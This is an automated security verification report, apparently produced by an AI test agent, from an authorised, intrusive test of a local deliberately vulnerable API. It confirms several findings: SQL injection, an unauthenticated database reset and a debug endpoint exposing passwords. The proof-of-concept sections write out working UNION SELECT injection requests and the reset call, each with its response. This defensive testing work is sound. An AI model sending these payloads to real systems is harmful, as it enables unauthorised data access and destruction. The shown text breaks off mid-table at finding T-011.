# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/vampi/standard/20261224-143019/assessment/appsec-assessment-vampi-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-vampi-standard.html)
- **Run:** 2026-12-24 14:40 UTC · AppSec Verifier 0.1.0a1 (83fc175a, 2026-12-24) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-24 14:40 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 8/8 scheduled findings started (100%) · 10/10 runs including variants
- **Undecided** 3 other · 1 insufficient evidence (by attempt)
- **Confirmed in code, no runtime result** 2 other (by attempt)
- **Test agent** 59 model calls · 568.26s · $0.9407 at API prices
- **Technical QA** 11 model calls · 113.00s · $0.3111 at API prices
- **Presentation** 8 model calls · 74.80s · $0.1113 at API prices
- **Evidence QA** 6 model calls · 52.44s · $0.2022 at API prices

## Summary

🟥 **4 verified** · 🟦 1 confirmed in code · 🟨 3 undecided · 17 unsupported or incomplete · 25 of 25 findings selected · no rating changed

**Confirmed by assessment severity** 2 critical · 1 high · 1 medium

**Findings requiring review (3)**

- [T-001](#t-001) · 1 open evidence issue
- [T-010](#t-010) · Technical QA needs attention
- [T-011](#t-011) · Technical QA needs attention

**Coverage gaps** 17 unsupported or incomplete

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 1 | 0 | 0 | 1 | 0 | 0 |
| Access control | 6 | 6 | 3 | 1 | 0 | 2 | 0 | 0 |
| Other | 17 | 0 | 0 | 0 | 0 | 0 | 0 | 17 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for.

### SQL injection · 1 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 1 open evidence issue | [T-001](#t-001) · SQL injection in user lookup by username — models/user_model.py:73 | 🔴 Critical | The answer returned the Verifier's marker for one control and not for its complement. |
| 🟨 Undecided | [T-004](#t-004) · SQL injection — models/user_model.py:73 | 🟠 High | Agent's assessment: The finding's evidence (models/user_model.py:73, api_views/users.py:47) traces a raw-SQL sink reached via get_by_username, and the only route mapping to that handler, GET /users/v1/{username} from ope |

### Access control · 3 of 6 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-005](#t-005) · Unauthenticated database reset endpoint — api_views/main.py:7 | 🔴 Critical | Without a login the same answer as account-1, compared in code; a random path next to it: 404. |
| 🟥 **Verified** | [T-006](#t-006) · Unauthenticated debug endpoint exposes passwords — api_views/users.py:25 | 🟠 High | Without a login the same answer as account-1, compared in code; a random path next to it: 404. |
| 🟥 **Verified** | [T-022](#t-022) · Unauthenticated lookup of any user's profile — api_views/users.py:46 | 🟡 Medium | Without a login the same answer as admin-1, compared in code; a random path next to it: 404. |
| 🟦 Confirmed in code (2 variants) · Technical QA needs attention | [T-010](#t-010) · Broken object level authorization on book lookup — api_views/books.py:51 | 🟠 High | Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers. |
| 🟨 Undecided (2 variants) · Technical QA needs attention | [T-011](#t-011) · Password change allowed for any user — api_views/users.py:187 | 🟠 High | No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟨 Undecided | [T-012](#t-012) · Debug listing exposes all users and passwords — api_views/users.py:25 | 🟠 High | No proof: the agent's confirmation failed the proof check: a confirmed verdict must cite at least two steps in proof_steps. |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-013"></a>T-013 · Mass assignment of admin flag at registration — api_views/users.py:60 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-002"></a>T-002 · Password change needs no current password and accepts — api_views/users.py:189 | 🟠 High | no test method for CWE-620 |
| <a id="t-003"></a>T-003 · Hardcoded JWT signing key allows token forgery — config.py:13 | 🟠 High | no test method for CWE-798 |
| <a id="t-007"></a>T-007 · Plaintext password storage and comparison — api_views/users.py:93 | 🟠 High | no test method for CWE-256 |
| <a id="t-008"></a>T-008 · Flask debug mode enabled on all interfaces — app.py:19 | 🟠 High | no test method for CWE-489 |
| <a id="t-009"></a>T-009 · Passwords stored and compared in plaintext — api_views/users.py:68 | 🟠 High | no test method for CWE-916 |
| <a id="t-014"></a>T-014 · Missing Container Image Signing — docker-image.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-015"></a>T-015 · Third-party GitHub Actions pinned to mutable tags | 🟡 Medium | no test method for CWE-829 |
| <a id="t-016"></a>T-016 · Unpinned base image in container build | 🟡 Medium | no test method for CWE-1104 |
| <a id="t-017"></a>T-017 · Hardcoded Flask SECRET_KEY in source — config.py:13 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-018"></a>T-018 · User and password enumeration — api_views/users.py:103 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-019"></a>T-019 · Login and registration reveal which accounts exist — api_views/users.py:106 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-020"></a>T-020 · No login throttling or lockout — api_views/users.py:93 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-021"></a>T-021 · Regular expression DoS in email update — api_views/users.py:145 | 🟡 Medium | no test method for CWE-1333 |
| <a id="t-023"></a>T-023 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:8 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-024"></a>T-024 · Missing Workflow Permissions Block — docker-image.yml:9 | 🟡 Medium | no test method for CWE-732 |
| <a id="t-025"></a>T-025 · Deployment lacks browser or transport protections | 🟡 Medium | no test method for CWE-693 |

## Tested findings

### SQL injection

<a id="t-001"></a>
#### 🟥 T-001 · SQL injection in user lookup by username — models/user_model.py:73

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-24 14:41 UTC | [F-001](../assessment/appsec-assessment-vampi-standard.html#t-001) | 1 open evidence issue |

**What the test showed:** SQL injection through username, because a statement added to username returned the Verifier's marker.

- ✓ **Why this proves it:** The answer returned the marker the Verifier generated for one control and not for its complement, so the injected statement ran.
- ✓ **All steps:** baseline input, steps 17, 20: 200; true condition, steps 18, 21: its marker returned; false condition, steps 19, 22: its marker returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /users/v1/name1%27` | anonymous | 500, 44702 bytes |
| 4 | `GET /users/v1/name1%27%27` | anonymous | 404, 48 bytes |
| 5 | `GET /users/v1/name1%22` | anonymous | 404, 48 bytes |
| 6 | `GET /users/v1/name1%22%22` | anonymous | 404, 48 bytes |
| 7 | `GET /users/v1/name1%60` | anonymous | 404, 48 bytes |
| 8 | `GET /users/v1/name1%60%60` | anonymous | 404, 48 bytes |
| 9 | `GET /users/v1/name1%27` | anonymous | 500, 44702 bytes |
| 10 | `GET /users/v1/name1%27%27` | anonymous | 404, 48 bytes |
| 11 | `GET /users/v1/name1%22` | anonymous | 404, 48 bytes |
| 12 | `GET /users/v1/name1%22%22` | anonymous | 404, 48 bytes |
| 13 | `GET /users/v1/name1%60` | anonymous | 404, 48 bytes |
| 14 | `GET /users/v1/name1%60%60` | anonymous | 404, 48 bytes |
| **17** | `GET /users/v1/name1` | anonymous | 200, 48 bytes |
| **18** | `GET /users/v1/%27%20UNION%20SELECT%20NULL%2C%27d4fc41f23997%27%7C%7C%270968444959de%27%2C…` | anonymous | 200, 57 bytes |
| **19** | `GET /users/v1/%27%20UNION%20SELECT%20NULL%2C%2773ec60f3a81e%27%7C%7C%27353d8473d75d%27%2C…` | anonymous | 200, 57 bytes |
| … | 3 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-1.png](evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-1.png)

![Evidence image evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-3.png](evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-3.png)

![Evidence image evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-explanation-1.png](evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-001-bfdc41ab0eece214-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated GET to /users/v1/{username} with a UNION SELECT payload in the username path segment causes the SQL query to return attacker-chosen data instead of the real user record: the response's username field echoes the injected marker, proving the input is concatenated unescaped into the backend SQL query.
```

**Normal request · step 17** · `GET /users/v1/name1` as anonymous → 200, 48 bytes

```text
Test agent: Baseline request for legitimate user name1
⟦name1⟧: Baseline legitimate username for comparison
```

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "⟦name1⟧", "email": "mail1@mail.com"}
```

**Attack · step 18** · `GET /users/v1/%27%20UNION%20SELECT%20NULL%2C%27d4fc41f23997%27%7C%7C%270968444959de%27%2C…` as anonymous → 200, 57 bytes

```text
Test agent: UNION SELECT payload with marker d4fc41f23997... injected into username path segment
Verifier's observation: its marker returned
⟦d4fc41f239970968444959de⟧: Injected marker returned instead of a real username
```

```http
GET /users/v1/' UNION SELECT NULL,'d4fc41f23997'||'0968444959de',NULL,NULL,NULL --  HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "⟦d4fc41f239970968444959de⟧", "email": "None"}
```

**Control · step 19** · `GET /users/v1/%27%20UNION%20SELECT%20NULL%2C%2773ec60f3a81e%27%7C%7C%27353d8473d75d%27%2C…` as anonymous → 200, 57 bytes

```text
Test agent: Same UNION SELECT with a different random marker, ruling out coincidence
Verifier's observation: its marker returned
⟦73ec60f3a81e353d8473d75d⟧: Different control marker also reflected, not a boolean branch
```

```http
GET /users/v1/' UNION SELECT NULL,'73ec60f3a81e'||'353d8473d75d',NULL,NULL,NULL --  HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "⟦73ec60f3a81e353d8473d75d⟧", "email": "None"}
```

**Normal request · step 20** · `GET /users/v1/name1` as anonymous → 200, 48 bytes

```text
Test agent: Repeat baseline request for name1
```

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "name1", "email": "mail1@mail.com"}
```

**Outcome · step 21** · `GET /users/v1/%27%20UNION%20SELECT%20NULL%2C%27d4fc41f23997%27%7C%7C%270968444959de%27%2C…` as anonymous → 200, 57 bytes

```text
Test agent: Repeat UNION SELECT attack; marker reflected again, confirming reproducibility
Verifier's observation: its marker returned
```

```http
GET /users/v1/' UNION SELECT NULL,'d4fc41f23997'||'0968444959de',NULL,NULL,NULL --  HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "d4fc41f239970968444959de", "email": "None"}
```

**Control · step 22** · `GET /users/v1/%27%20UNION%20SELECT%20NULL%2C%2773ec60f3a81e%27%7C%7C%27353d8473d75d%27%2C…` as anonymous → 200, 57 bytes

```text
Test agent: Repeat control with distinct random marker, also reflected successfully
Verifier's observation: its marker returned
```

```http
GET /users/v1/' UNION SELECT NULL,'73ec60f3a81e'||'353d8473d75d',NULL,NULL,NULL --  HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "73ec60f3a81e353d8473d75d", "email": "None"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/users/v1/{username}` as code.
- **Test** — Recorded 18 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — The answer returned the Verifier's marker for one control and not for its complement.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /users/v1/{username}
Responses  baseline 200, 48 B; crafted 500 · 404 · 200, 57 B

the agent said: "The username path segment is interpolated unescaped into a SQL query, allowing a UNION SELECT to inject a marker value returned in the response."
```

</details>

Cross-run key `models/user_model.py|CWE-89` · files: `evidence/T-001-bfdc41ab0eece214-exchanges.json`, `evidence/T-001-bfdc41ab0eece214-poc.har`, `evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-1.png`, `evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-http-3.png`, `evidence/T-001-bfdc41ab0eece214-sql-injection-in-user-lookup-by-username-explanation-1.png` · [test details](#details-t-001)

<a id="t-004"></a>
#### 🟨 T-004 · SQL injection — models/user_model.py:73

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-89 · injection | clear | 2026-12-24 14:43 UTC | [F-004](../assessment/appsec-assessment-vampi-standard.html#t-004) |

**Why not confirmed:** Agent's assessment: The finding's evidence (models/user_model.py:73, api_views/users.py:47) traces a raw-SQL sink reached via get_by_username, and the only route mapping to that handler, GET /users/v1/{username} from openapi3.yml, was confirmed live and retur….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **7** | `GET /users/v1/name1` | anonymous | 200, 48 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-004-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 7** · `GET /users/v1/name1` as anonymous → 200, 48 bytes

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{"username": "name1", "email": "mail1@mail.com"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding's evidence (models/user_model.py:73, api_views/users.py:47) traces a raw-SQL sink reached via get_by_username, and the only route mapping to that handler, GET /users/v1/{username} from openapi3.yml, was conf….

Cross-run key `models/user_model.py|CWE-89` · files: `evidence/T-004-poc.har`, `evidence/T-004-sql-injection-http-1.png` · [test details](#details-t-004)

### Access control

<a id="t-005"></a>
#### 🟥 T-005 · Unauthenticated database reset endpoint — api_views/main.py:7

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-306 · access control | clear | 2026-12-24 14:44 UTC | [F-005](../assessment/appsec-assessment-vampi-standard.html#t-005) |

**What the test showed:** Missing authentication, because without a login, GET /createdb returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 404 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-005; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /createdb` | account-1 | 200, 36 bytes |
| **3** | `GET /createdb` | anonymous | 200, 36 bytes |
| **4** | `GET /vrf49795e09bc939ace` | anonymous | 404, 205 bytes |

##### Evidence images

![Evidence image evidence/T-005-unauthenticated-database-reset-endpoint-http-1.png](evidence/T-005-unauthenticated-database-reset-endpoint-http-1.png)

![Evidence image evidence/T-005-unauthenticated-database-reset-endpoint-http-2.png](evidence/T-005-unauthenticated-database-reset-endpoint-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-005-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept.

```text
Test agent's account: The /createdb endpoint, which resets the database and reseeds default users, answers successfully to an unauthenticated request exactly as it does to a signed-in account, while a neighboring random path returns 404 not found. This confirms the reset endpoint has no authentication check.
```

**Normal request · step 2** · `GET /createdb` as account-1 → 200, 36 bytes

```text
Test agent: Signed-in account requests the reset endpoint
```

```http
GET /createdb HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /createdb` as anonymous → 200, 36 bytes

```text
Test agent: Same request sent with no credentials at all
```

```http
GET /createdb HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{ "message": "Database populated." }
```

**Control · step 4** · `GET /vrf49795e09bc939ace` as anonymous → 404, 205 bytes

```text
Test agent: Unauthenticated request to an unrelated random path for comparison
```

```http
GET /vrf49795e09bc939ace HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/createdb` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 404.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /createdb
Responses  crafted 200, 36 B · 404, 205 B

the agent said: "GET /createdb requires no authentication, allowing any caller to reset the database; comparing a signed-in account to no credentials should yield identical access."
```

</details>

Cross-run key `api_views/main.py|CWE-306` · files: `evidence/T-005-exchanges.json`, `evidence/T-005-poc.har`, `evidence/T-005-unauthenticated-database-reset-endpoint-http-1.png`, `evidence/T-005-unauthenticated-database-reset-endpoint-http-2.png` · [test details](#details-t-005)

<a id="t-006"></a>
#### 🟥 T-006 · Unauthenticated debug endpoint exposes passwords — api_views/users.py:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-200 · access control | clear | 2026-12-24 14:45 UTC | [F-006](../assessment/appsec-assessment-vampi-standard.html#t-006) |

**What the test showed:** Exposure of sensitive information, because without a login, GET /users/v1/_debug returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 404 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-006; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /users/v1/_debug` | account-1 | 200, 382 bytes |
| **3** | `GET /users/v1/_debug` | anonymous | 200, 382 bytes |
| **4** | `GET /users/v1/vrf42cd0dedb949b5db` | anonymous | 404, 48 bytes |
| 8 | `GET /users/v1/_debug` | account-1 | 200, 382 bytes |

##### Evidence images

![Evidence image evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-1.png](evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-1.png)

![Evidence image evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-2.png](evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept.

```text
Test agent's account: An unauthenticated GET to /users/v1/_debug returned the full user list with usernames, emails, admin flags and passwords for all accounts (including the admin), identical to what a signed-in account received. A neighboring random path returned 404, confirming this is a specific exposed debug route rather than a general lack of routing.
```

**Normal request · step 2** · `GET /users/v1/_debug` as account-1 → 200, 382 bytes

```text
Test agent: Signed-in account requests the debug endpoint
```

```http
GET /users/v1/_debug HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /users/v1/_debug` as anonymous → 200, 382 bytes

```text
Test agent: Same endpoint requested with no credentials at all
```

```http
GET /users/v1/_debug HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

{
  "users": [
    {
      "admin": false,
      "email": "mail1@mail.com",
      "password": "[credential withheld]",
      "username": "name1"
    },
    {
      "admin": false,
      "email": "mail2@mail.com",
      "password": "[credential withheld]",
```

**Control · step 4** · `GET /users/v1/vrf42cd0dedb949b5db` as anonymous → 404, 48 bytes

```text
Test agent: Control request to a random neighboring path without credentials
```

```http
GET /users/v1/vrf42cd0dedb949b5db HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/users/v1/_debug` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 404.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /users/v1/_debug
Responses  crafted 200, 382 B · 404, 48 B

the agent said: "The debug endpoint returns all users' plaintext passwords to any caller, including without credentials, which should require admin or no access at all."
```

</details>

Cross-run key `api_views/users.py|CWE-200` · files: `evidence/T-006-exchanges.json`, `evidence/T-006-poc.har`, `evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-1.png`, `evidence/T-006-unauthenticated-debug-endpoint-exposes-passwords-http-2.png` · [test details](#details-t-006)

<a id="t-022"></a>
#### 🟥 T-022 · Unauthenticated lookup of any user's profile — api_views/users.py:46

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-24 14:52 UTC | [F-022](../assessment/appsec-assessment-vampi-standard.html#t-022) |

**What the test showed:** Missing authorization, because without a login, GET /users/v1/name1 returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 6, identical as compared in code (step 8).
- ✓ **Control:** random path next to it, without login: 404 (step 9), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-022; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /users/v1/_debug` | account-1 | 200, 382 bytes |
| 3 | `GET /users/v1/name1` | anonymous | 200, 48 bytes |
| **5** | `GET /users/v1/name1` | admin-1 | 200, 48 bytes |
| **6** | `GET /users/v1/name1` | account-1 | 200, 48 bytes |
| **7** | `GET /users/v1/name1` | account-2 | 200, 48 bytes |
| **8** | `GET /users/v1/name1` | anonymous | 200, 48 bytes |
| **9** | `GET /users/v1/vrfb71e19dfb23da6dd` | anonymous | 404, 48 bytes |
| 12 | `GET /users/v1/name1` | account-1 | 200, 48 bytes |

##### Evidence images

![Evidence image evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-1.png](evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-1.png)

![Evidence image evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-2.png](evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-022-3ee03b8b58c52d18-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated request to GET /users/v1/name1 returned the same user profile (username and email) as requests made by account-1, account-2, and admin-1, while a request to a nonexistent, randomly marked user path returned 404. This confirms anyone can read any user's email without logging in.
```

**Attack · step 8** · `GET /users/v1/name1` as anonymous → 200, 48 bytes

```text
Test agent: Unauthenticated GET of a named user's profile
⟦{"username": "name1", "email": "mail1@mail.com"}⟧: Email disclosed without authentication
```

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

⟦{"username": "name1", "email": "mail1@mail.com"}⟧
```

**Control · step 5** · `GET /users/v1/name1` as admin-1 → 200, 48 bytes

```text
Test agent: Same request as privileged admin-1 account, identical result
```

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 6** · `GET /users/v1/name1` as account-1 → 200, 48 bytes

```text
Test agent: Same request as normal account-1, identical result
```

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 7** · `GET /users/v1/name1` as account-2 → 200, 48 bytes

```text
Test agent: Same request as normal account-2, identical result
```

```http
GET /users/v1/name1 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 9** · `GET /users/v1/vrfb71e19dfb23da6dd` as anonymous → 404, 48 bytes

```text
Test agent: Unauthenticated GET of nonexistent marked username returns 404, ruling out blanket 200 responses
```

```http
GET /users/v1/vrfb71e19dfb23da6dd HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/users/v1/name1` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses.
- **Result** — Without a login the same answer as admin-1, compared in code; a random path next to it: 404.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /users/v1/name1
Responses  crafted 200, 48 B · 404, 48 B

the agent said: "GET /users/v1/{username} returns the named user's email without any authentication, same as an authenticated account would see."
```

</details>

Cross-run key `api_views/users.py|CWE-862` · files: `evidence/T-022-3ee03b8b58c52d18-exchanges.json`, `evidence/T-022-3ee03b8b58c52d18-poc.har`, `evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-1.png`, `evidence/T-022-3ee03b8b58c52d18-unauthenticated-lookup-of-any-user-s-profile-http-2.png` · [test details](#details-t-022)

<a id="t-010"></a>
#### 🟦 T-010 · Broken object level authorization on book lookup — api_views/books.py:51

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

**Limits:** 2 of 2 variants tested. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-010)

##### 🟦 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 14:53 UTC | [F-010](../assessment/appsec-assessment-vampi-standard.html#t-010) |

Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

Cross-run key `api_views/books.py|CWE-639`

##### 🟦 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 14:54 UTC | [F-010](../assessment/appsec-assessment-vampi-standard.html#t-010) |

Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers.

Cross-run key `api_views/books.py|CWE-639`

<a id="t-011"></a>
#### 🟨 T-011 · Password change allowed for any user — api_views/users.py:187

**Undecided** · confidence low · 🟠 High, unchanged

**Review** Technical QA needs attention

**Limits:** 2 of 2 variants tested. The evidence does not establish a conclusive result for this finding.

[test details](#details-t-011)

##### 🟨 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
